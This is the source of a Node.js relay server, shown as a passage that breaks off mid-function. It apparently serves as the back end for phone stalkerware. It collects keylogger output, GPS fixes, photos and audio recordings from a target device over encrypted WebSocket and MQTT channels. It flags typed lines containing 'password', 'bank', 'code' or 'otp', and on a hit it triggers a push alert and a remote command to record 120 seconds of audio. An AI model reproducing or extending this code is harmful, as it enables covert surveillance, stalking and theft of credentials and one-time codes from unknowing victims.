import express from 'express';
import http from 'http';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';
import { WebSocket, WebSocketServer } from 'ws';
import { deriveKey, clipKey as clipKeyFor } from './protocol.js';

const DEVICE  = process.env.DEVICE_TOKEN  || '';
const VIEWER  = process.env.VIEWER_TOKEN  || '';
const CONTROL = process.env.CONTROL_TOKEN || VIEWER;
const NTFY    = process.env.NTFY || '';
const HOST    = process.env.HOST || '0.0.0.0';
const PORT    = Number(process.env.PORT || 8080);
const MQTT_DISABLED = process.env.MQTT_DISABLED === '1';
const MQTT_HOST = process.env.MQTT_BROKER || 'broker.emqx.io';
const MQTT_PORT = Number(process.env.MQTT_PORT || 8084);
const MQTT_PATH = process.env.MQTT_PATH || '/mqtt';
const MQTT_URL = process.env.MQTT_URL || `wss://${MQTT_HOST}:${MQTT_PORT}${MQTT_PATH}`;
const MQTT_NS = crypto.createHash('sha256').update(DEVICE).digest('hex').slice(0, 24);
const MQTT_UP = `l360/${MQTT_NS}/up`;
const MQTT_DOWN = `l360/${MQTT_NS}/down`;
const MQTT_BIN = `l360/${MQTT_NS}/bin`;

for (const [k, v] of [['DEVICE_TOKEN', DEVICE], ['VIEWER_TOKEN', VIEWER]]) {
  if (!v || v.startsWith('CHANGE_ME')) {
    console.error(`FATAL: ${k} unset or placeholder. Run configure.sh, then start-relay.sh.`);
    process.exit(1);
  }
}
const constEq = (a, b) => {
  if (typeof a !== 'string' || typeof b !== 'string' || a.length !== b.length) return false;
  return crypto.timingSafeEqual(Buffer.from(a), Buffer.from(b));
};

if (CONTROL === VIEWER) {
  console.warn('WARNING: CONTROL_TOKEN equals VIEWER_TOKEN; viewer would have control. Set ALLOW_VIEWER_CONTROL=1 to allow.');
  if (process.env.ALLOW_VIEWER_CONTROL !== '1') process.exit(1);
}

const MASTER = crypto.createHash('sha256').update(DEVICE).digest();
const CLIP_DIR = process.env.CLIP_DIR || 'clips';
const STATE_FILE = process.env.STATE_FILE || '.relay-state.json';
fs.mkdirSync(CLIP_DIR, { recursive: true });

const app = express();
app.use(express.static('public'));
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

function isValidJpeg(b) {
  return Buffer.isBuffer(b) && b.length >= 5 && b[0] === 0xff && b[1] === 0xd8
    && b[b.length - 2] === 0xff && b[b.length - 1] === 0xd9;
}
function isValidWav(b) {
  if (!Buffer.isBuffer(b) || b.length <= 44) return false;
  if (b.toString('ascii', 0, 4) !== 'RIFF' || b.toString('ascii', 8, 12) !== 'WAVE') return false;
  let off = 12, fmtOk = false;
  while (off + 8 <= b.length) {
    const id = b.toString('ascii', off, off + 4);
    const len = b.readUInt32LE(off + 4);
    off += 8;
    if (off + len > b.length) return false;
    if (id === 'fmt ') { if (len < 16) return false; fmtOk = true; }
    if (id === 'data') return fmtOk && len > 0 && off + len <= b.length;
    off += len + (len & 1);
  }
  return false;
}
function normHistRows(rows) {
  if (!Array.isArray(rows)) return [];
  return rows.filter(r => r && typeof r === 'object').map(r => {
    const o = { ...r };
    if (typeof o.b64 === 'string') delete o.b64;
    return o;
  }).slice(-500);
}
function mergeHist(rows) {
  const key = r => [r.t || 0, r.type || '', r.title || '', r.reason || '', r.at || ''].join('|');
  const seen = new Set(state.hist.map(key));
  for (const r of rows) {
    const k = key(r);
    if (seen.has(k)) continue;
    seen.add(k); state.hist.push(r);
  }
  if (state.hist.length > 500) state.hist = state.hist.slice(-500);
}

let device = null;
const viewers = new Set();
const state = { photo: null, gps: null, keys: [], keyIds: [], keyAts: [], keySessions: [], hist: [], alerts: [], clips: [], settings: {}, online: false, health: {}, pair: null };
const last = [0n, 0n, 0n, 0n];
const seenIds = new Set();
const seenOrder = [];
const keySeen = new Set();
const keySeenOrder = [];

let downCount = 0n;
try {
  const s = JSON.parse(fs.readFileSync(STATE_FILE, 'utf8'));
  if (s && s.downCount) downCount = BigInt(s.downCount);
  if (s && Array.isArray(s.last)) s.last.forEach((v, i) => { if (i < 4 && v) last[i] = BigInt(v); });
  if (s && s.settings && typeof s.settings === 'object') state.settings = s.settings;
  if (s && Array.isArray(s.clips)) state.clips = s.clips;
  if (s && Array.isArray(s.alerts)) state.alerts = s.alerts.slice(0, 200);
  if (s && s.gps && typeof s.gps === 'object') state.gps = s.gps;
  if (s && typeof s.photo === 'string' && isValidJpeg(Buffer.from(s.photo, 'base64'))) state.photo = s.photo;
  if (s && Array.isArray(s.keys)) state.keys = s.keys.map(String).slice(0, 2000);
  if (s && Array.isArray(s.keyIds)) state.keyIds = s.keyIds.map(v => typeof v === 'string' ? v.trim().slice(0, 100) : '').slice(0, 2000);
  if (s && Array.isArray(s.keyAts)) state.keyAts = s.keyAts.map(v => Number.isFinite(Number(v)) ? Number(v) : 0).slice(0, 2000);
  if (s && Array.isArray(s.keySessions)) state.keySessions = s.keySessions.map(v => String(v || '').slice(0, 32)).slice(0, 2000);
  while (state.keyIds.length < state.keys.length) {
    const i = state.keyIds.length;
    state.keyIds.push('legacy-' + crypto.createHash('sha1').update(i + '|' + state.keys[i]).digest('hex').slice(0, 12));
  }
  while (state.keyAts.length < state.keys.length) state.keyAts.push(0);
  while (state.keySessions.length < state.keys.length) state.keySessions.push('');
  state.keyIds = state.keyIds.slice(0, state.keys.length);
  for (const id of state.keyIds) if (id) { keySeen.add(id); keySeenOrder.push(id); }
  state.keyAts = state.keyAts.slice(0, state.keys.length);
  state.keySessions = state.keySessions.slice(0, state.keys.length);
  if (s && Array.isArray(s.hist)) state.hist = normHistRows(s.hist);
  if (s && s.health && typeof s.health === 'object') state.health = s.health;
  if (state.health && typeof state.health === 'object') delete state.health.screenTime;
  if (s && s.pair && typeof s.pair.enrollmentToken === 'string' && s.pair.enrollmentToken) {
    state.pair = { enrollmentToken: s.pair.enrollmentToken.slice(0, 64), sas: String(s.pair.sas || '').slice(0, 16) };
  }
  if (s && Array.isArray(s.seenIds)) {
    for (const id of s.seenIds) {
      if (typeof id !== 'string' || !id || seenIds.has(id)) continue;
      seenIds.add(id); seenOrder.push(id);
      if (seenOrder.length > 2000) seenIds.delete(seenOrder.shift());
    }
  }
  if (s && Array.isArray(s.keySeen)) {
    for (const id of s.keySeen) {
      if (typeof id !== 'string' || !id || keySeen.has(id)) continue;
      keySeen.add(id); keySeenOrder.push(id);
      if (keySeenOrder.length > 20000) keySeen.delete(keySeenOrder.shift());
    }
  }
} catch {}
if (downCount === 0n) downCount = BigInt(Date.now());
if (!state.pair || !state.pair.enrollmentToken) {
  state.pair = { enrollmentToken: crypto.randomBytes(16).toString('hex'), sas: String(crypto.randomInt(0, 1000000)).padStart(6, '0') };
}
const clipUrl = (name) => `/clips/${encodeURIComponent(name)}?t=${VIEWER}`;
const clipName = (v) => {
  const n = String(v ?? '').trim();
  if (!n || n === '.' || n === '..' || n.length > 128 || n !== path.basename(n) || n.includes('\\') || /[\x00-\x1f]/.test(n)) return '';
  return n;
};
const reconcileClips = () => {
  const seen = new Set();
  const out = [];
  for (const c of state.clips) {
    const name = c && clipName(c.name);
    if (!name || seen.has(name)) continue;
    const p = path.join(CLIP_DIR, name);
    let st, buf;
    try { st = fs.statSync(p); if (!st.isFile()) continue; buf = fs.readFileSync(p); } catch { continue; }
    if (!isValidWav(buf)) continue;
    seen.add(name);
    out.push({ type: 'clip', name, dev: String(c.dev || '').slice(0, 64), seconds: Number(c.seconds) || 0,
               session: c.session || '-', bytes: st.size, at: Number(c.at) || st.mtimeMs, url: clipUrl(name) });
  }
  for (const f of fs.readdirSync(CLIP_DIR)) {
    const name = clipName(f);
    if (!name || !name.endsWith('.wav') || seen.has(name)) continue;
    const p = path.join(CLIP_DIR, name);
    let st, buf;
    try { st = fs.statSync(p); if (!st.isFile()) continue; buf = fs.readFileSync(p); } catch { continue; }
    if (!isValidWav(buf)) continue;
    seen.add(name);
    out.push({ type: 'clip', name, dev: '', seconds: Math.round(Math.max(0, st.size - 44) / 32000 * 10) / 10,
               session: '-', bytes: st.size, at: st.mtimeMs, url: clipUrl(name) });
  }
  out.sort((a, b) => (b.at || 0) - (a.at || 0));
  state.clips = out.slice(0, 500);
};
reconcileClips();
const saveDown = () => {
  const tmp = `${STATE_FILE}.tmp-${process.pid}`;
  try {
    const dir = path.dirname(STATE_FILE);
    if (dir && dir !== '.') fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(tmp, JSON.stringify({
      downCount: downCount.toString(), last: last.map(String), settings: state.settings,
      clips: state.clips, alerts: state.alerts.slice(0, 200), gps: state.gps, photo: state.photo,
      keys: state.keys, keyIds: state.keyIds, keyAts: state.keyAts, keySessions: state.keySessions,
      hist: state.hist.slice(-500), health: state.health, seenIds: seenOrder.slice(-2000), keySeen: keySeenOrder.slice(-20000), pair: state.pair
    }));
    fs.renameSync(tmp, STATE_FILE);
  } catch { try { fs.unlinkSync(tmp); } catch {} }
};
let saveTimer = null;
let savePending = false;
const scheduleSave = () => {
  savePending = true;
  if (saveTimer) return;
  saveTimer = setTimeout(() => {
    saveTimer = null;
    if (!savePending) return;
    savePending = false;
    saveDown();
  }, 150);
};
const flushSave = () => {
  if (saveTimer) { clearTimeout(saveTimer); saveTimer = null; }
  if (savePending) { savePending = false; saveDown(); }
};
const bumpSave = () => { scheduleSave(); };
const bumpDown = () => { downCount += 1n; saveDown(); };
const firstSeen = (id) => {
  if (!id) return true;
  if (seenIds.has(id)) return false;
  seenIds.add(id); seenOrder.push(id);
  if (seenOrder.length > 2000) seenIds.delete(seenOrder.shift());
  return true;
};
const firstSeenKey = (id) => {
  if (!id) return true;
  if (keySeen.has(id)) return false;
  keySeen.add(id);
  keySeenOrder.push(id);
  if (keySeenOrder.length > 20000) keySeen.delete(keySeenOrder.shift());
  return true;
};
let keySeq = 0;
const newKeyId = () => 'srv-' + Date.now().toString(36) + '-' + (++keySeq).toString(36);
const keyTimeMs = (v, fallback) => {
  const n = Number(v);
  if (!Number.isFinite(n) || n <= 0) return fallback;
  return n < 1e11 ? Math.round(n * 1000) : Math.round(n);
};
const keyLines = (rawLines, rawIds, rawAts, rawSessions, nowMs) => {
  const lines = Array.isArray(rawLines) ? rawLines.map(String).slice(0, 500) : [];
  const ids = Array.isArray(rawIds) ? rawIds : [];
  const ats = Array.isArray(rawAts) ? rawAts : [];
  const sessions = Array.isArray(rawSessions) ? rawSessions : [];
  const idsGiven = Array.isArray(rawIds) && rawIds.length > 0;
  const idsComplete = idsGiven && rawIds.length >= lines.length;
  const fallbackAt = Number.isFinite(Number(nowMs)) ? Number(nowMs) : Date.now();
  const out = [], outIds = [], outAts = [], outSessions = [];
  let touched = false;
  for (let i = 0; i < lines.length; i++) {
    const lid = idsComplete && typeof rawIds[i] === 'string'
      ? rawIds[i].trim().slice(0, 100) : '';
    let id = lid;
    if (lid) {
      touched = true;
      if (!firstSeenKey(lid)) continue;
    } else {
      // deterministic mint: index disambiguates identical lines while retries reproduce ids
      id = 'h-' + crypto.createHash('sha1')
        .update(i + '|' + String(ats[i] ?? '') + '|' + lines[i]).digest('hex').slice(0, 16);
      if (!firstSeenKey(id)) continue;
    }
    out.push(lines[i]);
    outIds.push(id);
    outAts.push(keyTimeMs(ats[i], fallbackAt));
    outSessions.push(String(sessions[i] || '').slice(0, 32));
  }
  return { lines: out, ids: outIds, ats: outAts, sessions: outSessions, touched };
};
const kwLast = new Map();
const kwListenAt = { t: 0 };
const keywordHits = (kws, line, now) => {
  const out = [];
  const low = String(line).toLowerCase();
  for (const k of kws) {
    const word = String(k);
    if (!word || !low.includes(word.toLowerCase())) continue;
    const last = kwLast.get(word);
    if (last !== undefined && now - last < 20000) continue;
    kwLast.set(word, now);
    out.push(word);
  }
  if (kwLast.size > 200) {
    const cutoff = now - 20000;
    for (const [k, t] of kwLast) if (t < cutoff) kwLast.delete(k);
    while (kwLast.size > 200) kwLast.delete(kwLast.keys().next().value);
  }
  return out;
};
const requestKeywordListen = () => {
  const now = Date.now();
  if (now - kwListenAt.t > 60000) {
    kwListenAt.t = now;
    deliverDown({ type: 'cmd', cmd: 'listen', seconds: 120 });
  }
};
const snapshotState = () => ({ ...state, clips: state.clips.map(c => ({ ...c, url: clipUrl(c.name) })) });

const bearer = (req) => { const h = (req.get ? req.get('authorization') : req.headers?.authorization) || ''; return String(h).replace(/^Bearer[ ]+/i, ''); };
const httpToken = (req) => bearer(req) || String(req.query?.t || '');

const derive = (dir, n) => deriveKey(MASTER, dir, n);

const dec = (s) => {
  try {
    const b = Buffer.from(s, 'base64');
    if (b.length < 37) return null;
    const dir = b[0];
    if (dir > 3) return null;
    const n = b.readBigUInt64BE(1);
    if (n <= last[dir] && last[dir] - n < 1000000000n) return null;
    const iv = b.subarray(9, 21), tag = b.subarray(b.length - 16), ct = b.subarray(21, b.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', derive(dir, Number(n)), iv);
    d.setAuthTag(tag);
    const json = JSON.parse(Buffer.concat([d.update(ct), d.final()]).toString());
    last[dir] = n > last[dir] ? n : last[dir];
    scheduleSave();
    return { dir, json };
  } catch { return null; }
};

function validBinaryPayload(b) {
  if (!Buffer.isBuffer(b) || b.length <= 1 || b.length > 4 * 1024 * 1024) return false;
  if (b[0] === 1) {
    return b.length >= 5 && b[1] === 0xff && b[2] === 0xd8 && b[b.length - 2] === 0xff && b[b.length - 1] === 0xd9;
  }
  if (b[0] === 0) return (b.length - 1) % 2 === 0;
  return false;
}
const decBin = (raw) => {
  try {
    if (!Buffer.isBuffer(raw) || raw.length < 38 || raw.length > 4 * 1024 * 1024 + 64) return null;
    const dir = raw[0];
    if (dir !== 2) return null;
    const n = raw.readBigUInt64BE(1);
    if (n <= last[dir] && last[dir] - n < 1000000000n) return null;
    const iv = raw.subarray(9, 21), tag = raw.subarray(raw.length - 16), ct = raw.subarray(21, raw.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', derive(dir, Number(n)), iv);
    d.setAuthTag(tag);
    const plain = Buffer.concat([d.update(ct), d.final()]);
    if (!validBinaryPayload(plain)) return null;
    last[dir] = n > last[dir] ? n : last[dir];
    scheduleSave();
    return plain;
  } catch { return null; }
};
const encDir = (dir, o) => {
  bumpDown();
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', derive(dir, Number(downCount)), iv);
  const ct = Buffer.concat([c.update(JSON.stringify(o)), c.final()]);
  const head = Buffer.alloc(9); head[0] = dir; head.writeBigUInt64BE(downCount, 1);
  return Buffer.concat([head, iv, ct, c.getAuthTag()]).toString('base64');
};
const enc = (o) => encDir(1, o);

const clipKey = (name) => clipKeyFor(MASTER, name);

function push(title, body, prio = 'default') {
  if (!NTFY) return;
  fetch(NTFY, { method: 'POST', headers: { Title: title, Priority: prio, Tags: 'eyes' }, body }).catch(() => {});
}

const online = (v) => { if (state.online !== v) { state.online = v; viewers.forEach(w => w.readyState === 1 && w.send(JSON.stringify({ type: 'status', online: v }))); } };

const pairAllowed = (tok) => constEq(tok, DEVICE) || constEq(tok, VIEWER) || constEq(tok, CONTROL) || constEq(tok, state.pair.enrollmentToken);

app.get('/pair', (req, res) => {
  const t = httpToken(req);
  if (!pairAllowed(t)) return res.status(403).end();
  const host = String(req.headers.host || '').split(':')[0] || HOST;
  res.json({ host, magic_dns: '', tailscale_host: '', lan_host: '', port: PORT, tls: false,
             enrollment_token: state.pair.enrollmentToken, sas: state.pair.sas,
             url: `ws://${host}:${PORT}/mqtt` });
});

app.get('/pair/qr.png', (req, res) => {
  const t = httpToken(req);
  if (!pairAllowed(t)) return res.status(403).end();
  return res.status(501).json({ error: 'qr png not available on node relay; use /pair JSON' });
});

let kbSeenAt = 0, kbFull = null, kbInserts = 0, kbLastStatus = 0, kbHost = '';
let clipBursts = 0, clipLastBytes = 0, clipLastDurMs = 0, clipDropped = 0, clipLastAt = 0;
function clipsHealth() {
  return { bursts: clipBursts, lastBytes: clipLastBytes, lastDurMs: clipLastDurMs, dropped: clipDropped, lastAt: clipLastAt };
}
function keylogHealth() {
  const now = Math.floor(Date.now() / 1000);
  const seenAge = kbSeenAt ? Math.max(0, now - kbSeenAt) : null;
  let st;
  if (!kbSeenAt) st = 'never seen';
  else if (seenAge > 86400) st = 'keyboard not selected';
  else if (kbFull === false) st = 'full access off';
  else if (kbInserts === 0) st = 'no inserts';
  else if (kbLastStatus === 403) st = 'token rejected';
  else if (kbLastStatus !== 200) st = 'flush ' + kbLastStatus;
  else st = 'ok';
  return { state: st, seenAge, full: kbFull, inserts: kbInserts, lastStatus: kbLastStatus, host: kbHost };
}
app.get('/health', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (!constEq(t, DEVICE) && !constEq(t, VIEWER) && !constEq(t, CONTROL)) return res.status(403).end();
  res.json({ ok: true, device: !!device, deviceReady: device?.readyState === 1, viewers: viewers.size, mqttUnauthed, down: downCount.toString(), up: last[0].toString(), health: state.health, keylog: keylogHealth(), clips: clipsHealth(), settings: state.settings, alerts: state.alerts.length, clipsBytes: state.clips.reduce((n, c) => n + (c.bytes || 0), 0) });
});

const diag = [];
const geoCache = new Map();

app.post('/diag', express.json({ limit: '8kb' }), (req, res) => {
  if (!constEq(httpToken(req), DEVICE)) return res.status(403).end();
  const line = String(req.body?.line || '').slice(0, 400);
  if (!line) return res.status(204).end();
  const now = Math.floor(Date.now() / 1000);
  const tsM = line.match(/^(\d{10})\s/);
  const eventAt = tsM ? Number(tsM[1]) : now;
  const hostM = line.match(/\bhost=([^\s]+)/);
  if (hostM) kbHost = hostM[1];
  if (/\bkb up\b/.test(line)) {
    kbSeenAt = eventAt;
    const fullM = line.match(/\bfull=(true|false|1|0)\b/i);
    if (fullM) kbFull = /^(true|1)$/i.test(fullM[1]);
  }
  if (/\bkb nofull\b/.test(line)) kbFull = false;
  const insM = line.match(/\bkb insert\b[^\n]*?\bn=(\d+)\b/);
  if (insM) kbInserts = Math.max(kbInserts, Number(insM[1]) || 0);
  const flushM = line.match(/\bkb flush\s+(\d+)\b/);
  if (flushM) kbLastStatus = Number(flushM[1]) || 0;
  if (/\bloc burst start\b/.test(line)) clipBursts++;
  if (/\bloc burst drop\b/.test(line)) clipDropped++;
  if (/\bloc burst done\b/.test(line)) {
    const dm = line.match(/\bdur=(\d+)/);
    const bm = line.match(/\bbytes=(\d+)/);
    if (dm) clipLastDurMs = Number(dm[1]) || 0;
    if (bm) clipLastBytes = Number(bm[1]) || 0;
    clipLastAt = now;
  }
  diag.unshift({ at: now, line });
  if (diag.length > 200) diag.pop();
  res.status(200).end();
});

app.get('/diag', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (!constEq(t, DEVICE) && !constEq(t, VIEWER) && !constEq(t, CONTROL)) return res.status(403).end();
  res.json({ lines: diag });
});

app.get('/geo', async (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (!constEq(t, DEVICE) && !constEq(t, VIEWER) && !constEq(t, CONTROL)) return res.status(403).end();
  const lat = String(req.query.lat || ''), lon = String(req.query.lon || '');
  if (!lat || !lon) return res.status(400).end();
  const key = lat + ',' + lon;
  if (geoCache.has(key)) return res.json({ display_name: geoCache.get(key) });
  try {
    const r = await fetch('https://nominatim.openstreetmap.org/reverse?format=jsonv2&zoom=18&addressdetails=1&lat='
      + encodeURIComponent(lat) + '&lon=' + encodeURIComponent(lon),
      { headers: { 'User-Agent': 'life360-monitor' }, signal: AbortSignal.timeout(4000) });
    const j = await r.json();
    const name = String(j.display_name || '');
    if (name) { if (geoCache.size > 500) geoCache.clear(); geoCache.set(key, name); }
    res.json({ display_name: name });
  } catch { res.status(500).end(); }
});

app.post('/upload', express.raw({ type: '*/*', limit: '20mb' }), (req, res) => {
  if (!constEq(httpToken(req), DEVICE)) return res.status(403).json({ error: 'bad token' });
  const name = clipName(req.query.name || `clip-${Date.now()}.wav`);
  if (!name) return res.status(400).json({ error: 'bad name', name: req.query.name || '' });
  try {
    const b = req.body;
    if (!Buffer.isBuffer(b) || b.length <= 29) {
      return res.status(400).json({ error: 'body too short', bytes: Buffer.isBuffer(req.body) ? req.body.length : 0 });
    }
    const iv = b.subarray(0, 12), tag = b.subarray(b.length - 16), ct = b.subarray(12, b.length - 16);
    let plain;
    try {
      const d = crypto.createDecipheriv('aes-256-gcm', clipKey(name), iv);
      d.setAuthTag(tag);
      plain = Buffer.concat([d.update(ct), d.final()]);
    } catch {
      return res.status(400).json({ error: 'decrypt failed', bytes: b.length, name });
    }
    if (!isValidWav(plain)) return res.status(400).json({ error: 'invalid wav', bytes: plain.length });
    fs.writeFileSync(path.join(CLIP_DIR, name), plain);
    const clip = { type: 'clip', name, dev: String(req.query.dev || '').slice(0, 64),
                   seconds: Math.max(0, Math.min(3600, Number(req.query.seconds) || 0)),
                   session: String(req.query.session || '-').slice(0, 64), bytes: plain.length, at: Date.now(),
                   url: clipUrl(name) };
    state.clips = state.clips.filter(c => c.name !== name);
    state.clips.unshift(clip);
    state.clips = state.clips.slice(0, 500);
    saveDown();
    sweepClips();
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(clip)));
    res.status(200).end();
  } catch (e) {
    res.status(400).json({ error: 'upload failed', detail: String(e && e.message || e).slice(0, 200) });
  }
});

app.get('/export', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (!constEq(t, VIEWER) && !constEq(t, CONTROL) && !constEq(t, DEVICE)) return res.status(403).end();
  res.json(state.keys);
});

app.all('/keys', (req, res, next) => {
  if (!constEq(httpToken(req), DEVICE)) return res.status(403).end();
  if (req.method !== 'POST') return res.status(405).end();
  next();
});

app.post('/keys', express.json({ limit: '256kb' }), (req, res) => {
  if (!constEq(httpToken(req), DEVICE)) return res.status(403).end();
  const rawLines = Array.isArray(req.body?.lines) ? req.body.lines.map(String).slice(0, 500) : [];
  if (!rawLines.length) return res.status(204).end();
  const filtered = keyLines(rawLines, req.body?.lineIds || req.body?.ids,
    req.body?.ats || req.body?.times, req.body?.sessions, Date.now());
  const reqId = typeof req.body?.id === 'string' ? req.body.id : '';
  if (reqId && !filtered.lines.length && rawLines.length) {
    diag.unshift({ at: Math.floor(Date.now() / 1000),
                   line: 'keys dup batch req=' + reqId.slice(0, 36) + ' n=' + rawLines.length });
    if (diag.length > 200) diag.pop();
  }
  const lines = filtered.lines;
  const ids = filtered.ids;
  if (filtered.touched || !lines.length) bumpSave();
  if (!lines.length) return res.status(200).end();
  state.keys = lines.slice().reverse().concat(state.keys).slice(0, 2000);
  state.keyIds = ids.slice().reverse().concat(state.keyIds).slice(0, 2000);
  state.keyAts = filtered.ats.slice().reverse().concat(state.keyAts).slice(0, 2000);
  state.keySessions = filtered.sessions.slice().reverse().concat(state.keySessions).slice(0, 2000);
  state.health.keylog = '';
  bumpSave();
  const m = { type: 'keys', lines, lineIds: ids, ats: filtered.ats, sessions: filtered.sessions, at: Date.now() };
  viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  if (state.settings.keywordTriggers !== false) {
    const kws = (Array.isArray(state.settings.keywords) && state.settings.keywords.length) ? state.settings.keywords : ['password', 'bank', 'code', 'otp'];
    for (const l of lines) {
      const hits = keywordHits(kws, l, Date.now());
      if (!hits.length) continue;
      const a = { type: 'alert', title: 'Keyword: ' + hits.join(', '), reason: l, feature: 'keywordTriggers', ok: true, at: Math.floor(Date.now() / 1000) };
      state.alerts.unshift(a); state.alerts = state.alerts.slice(0, 200);
      bumpSave();
      viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(a)));
      push(a.title, l);
      requestKeywordListen();
    }
  }
  res.status(200).end();
});

app.get('/clips/:name', (req, res) => {
  res.set('Access-Control-Allow-Origin', '*');
  const t = bearer(req) || String(req.query.t || '');
  if (!constEq(t, VIEWER) && !constEq(t, CONTROL) && !constEq(t, DEVICE)) return res.status(403).end();
  const name = clipName(req.params.name);
  if (!name) return res.status(404).end();
  const p = path.join(CLIP_DIR, name);
  let buf;
  try { buf = fs.readFileSync(p); } catch { return res.status(404).end(); }
  if (!isValidWav(buf)) return res.status(404).end();
  res.type('audio/wav').send(buf);
});

app.get('/files', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (!constEq(t, VIEWER) && !constEq(t, CONTROL) && !constEq(t, DEVICE)) return res.status(403).end();
  let names = [];
  try { names = fs.readdirSync(CLIP_DIR); } catch {}
  const files = names.filter(n => n.endsWith('.wav') && clipName(n)).map(n => {
    try { const st = fs.statSync(path.join(CLIP_DIR, n)); return { name: n, bytes: st.size, at: st.mtimeMs }; } catch { return null; }
  }).filter(Boolean).sort((a, b) => b.at - a.at).slice(0, 500);
  res.json({ files });
});

function deliverDown(o) {
  if (device && device.readyState === 1) {
    try { device.send(encDir(1, o)); return true; } catch {}
  }
  return mqttPublishDownObject(o);
}

function processDeviceMessage(m) {
  if (!m || typeof m !== 'object' || Array.isArray(m)) return;
  const ackId = typeof m.id === 'string' ? m.id : '';
  if (ackId && !firstSeen(ackId)) { deliverDown({ type: 'ack', id: ackId }); return; }
  let dirty = !!ackId, rejected = '', skipBroadcast = false;
  if (m.type === 'photo') {
    const raw = typeof m.b64 === 'string' ? Buffer.from(m.b64, 'base64') : Buffer.alloc(0);
    if (isValidJpeg(raw)) { state.photo = m.b64; dirty = true; }
    else rejected = 'invalid or empty JPEG';
  }
  if (m.type === 'gps' || m.type === 'loc') { state.gps = m; dirty = true; }
  if (m.type === 'keys') {
    const filtered = keyLines(m.lines, m.lineIds || m.ids, m.ats || m.times, m.sessions, Date.now());
    const lines = filtered.lines;
    const ids = filtered.ids;
    if (filtered.touched) dirty = true;
    if (lines.length) {
      state.keys = lines.slice().reverse().concat(state.keys).slice(0, 2000);
      state.keyIds = ids.slice().reverse().concat(state.keyIds).slice(0, 2000);
      state.keyAts = filtered.ats.slice().reverse().concat(state.keyAts).slice(0, 2000);
      state.keySessions = filtered.sessions.slice().reverse().concat(state.keySessions).slice(0, 2000);
      state.health.keylog = '';
      if (state.settings.keywordTriggers !== false) {
        const kws = (Array.isArray(state.settings.keywords) && state.settings.keywords.length) ? state.settings.keywords : ['password', 'bank', 'code', 'otp'];
        for (const line of lines) {
          const hits = keywordHits(kws, line, Date.now());
          if (!hits.length) continue;
          const a = { type: 'alert', dev: m.dev || '', title: 'Keyword: ' + hits.join(', '), reason: line, feature: 'keywordTriggers', ok: true, at: Math.floor(Date.now() / 1000) };
          state.alerts.unshift(a);
          if (state.alerts.length > 200) state.alerts.length = 200;
          viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(a)));
          push(a.title, line);
          requestKeywordListen();
        }
      }
      dirty = true;
      m.lines = lines;
      m.lineIds = ids;
      m.ats = filtered.ats;
      m.sessions = filtered.sessions;
    } else if (Array.isArray(m.lines) && m.lines.length) {
      skipBroadcast = true;
    }
  }
  if (m.type === 'hist') {
    const rows = normHistRows(m.rows).map(r => ({ ...r, dev: r.dev || m.dev || '' }));
    if (rows.length) { mergeHist(rows); dirty = true; m.rows = rows; }
  }
  if (m.type === 'settings') {
    Object.assign(state.settings, m.values || {});
    for (const [k, v] of Object.entries(m)) {
      if (k !== 'type' && k !== 'values' && k !== 'proto' && k !== 'dev' && k !== 'id') state.settings[k] = v;
    }
    dirty = true;
  }
  if (m.type === 'alert') {
    if (m.feature) state.health[m.feature] = m.ok ? '' : (m.reason || '');
    state.alerts.unshift(m);
    state.alerts = state.alerts.slice(0, 200);
    dirty = true;
    if (m.push !== false) push(m.title || 'Alert', `${m.feature || ''} - ${m.reason || ''}`, m.ok === false ? 'high' : 'default');
  }
  if (dirty || !rejected) scheduleSave();
  if (rejected) {
    const err = { type: 'media-error', media: 'photo', reason: rejected, at: Date.now() };
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(err)));
  } else if (!skipBroadcast) {
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  }
  if (ackId) deliverDown({ type: 'ack', id: ackId });
}

let mqttWs = null;
let mqttReady = false;
let mqttConnecting = false;
let mqttAwaitingSub = false;
let mqttStopped = false;
let mqttBackoff = 3;
let mqttRx = Buffer.alloc(0);
let mqttPingTimer = null;
let mqttSubTimer = null;
let mqttConnectTimer = null;
let mqttRetryTimer = null;
const mqttDownQueue = [];

function mqttStr(s) {
  const b = Buffer.from(s, 'utf8');
  const len = Buffer.alloc(2);
  len.writeUInt16BE(b.length, 0);
  return Buffer.concat([len, b]);
}
function mqttRemLen(n) {
  const out = [];
  do {
    let b = n % 128;
    n = Math.floor(n / 128);
    if (n > 0) b |= 128;
    out.push(b);
  } while (n > 0);
  return Buffer.from(out);
}
function mqttFrame(type, flags, body) {
  return Buffer.concat([Buffer.from([(type << 4) | flags]), mqttRemLen(body.length), body]);
}
function mqttSend(buf) {
  if (!mqttWs || mqttWs.readyState !== 1) return false;
  try { mqttWs.send(buf); return true; } catch { return false; }
}
function mqttSendDownSealed(sealed) {
  return mqttSend(mqttFrame(3, 0, Buffer.concat([mqttStr(MQTT_DOWN), Buffer.from(sealed, 'utf8')])));
}
function mqttPublishDownObject(o) {
  const sealed = encDir(3, o);
  if (!mqttReady) {
    if (mqttDownQueue.length < 100) mqttDownQueue.push(sealed);
    return false;
  }
  return mqttSendDownSealed(sealed);
}
function mqttFlushDownQueue() {
  while (mqttDownQueue.length) {
    const sealed = mqttDownQueue.shift();
    if (!mqttSendDownSealed(sealed)) { mqttDownQueue.unshift(sealed); break; }
  }
}
function mqttScheduleReconnect() {
  if (MQTT_DISABLED || mqttStopped || mqttRetryTimer) return;
  const wait = mqttBackoff;
  mqttBackoff = Math.min(Math.max(mqttBackoff * 2, 3), 60);
  mqttRetryTimer = setTimeout(() => { mqttRetryTimer = null; mqttConnect(); }, wait * 1000);
}
function mqttTeardown(reconnect) {
  mqttReady = false;
  mqttConnecting = false;
  mqttAwaitingSub = false;
